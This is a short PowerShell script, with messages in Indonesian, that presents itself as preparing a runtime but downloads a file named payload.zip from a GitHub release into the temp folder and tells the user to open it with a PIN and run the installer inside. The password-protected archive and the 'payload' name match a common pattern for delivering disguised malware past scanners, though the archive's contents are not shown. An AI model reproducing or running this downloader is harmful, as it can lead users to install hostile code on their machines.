$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-rp.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/YuuGR1337/peroxy-rp/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
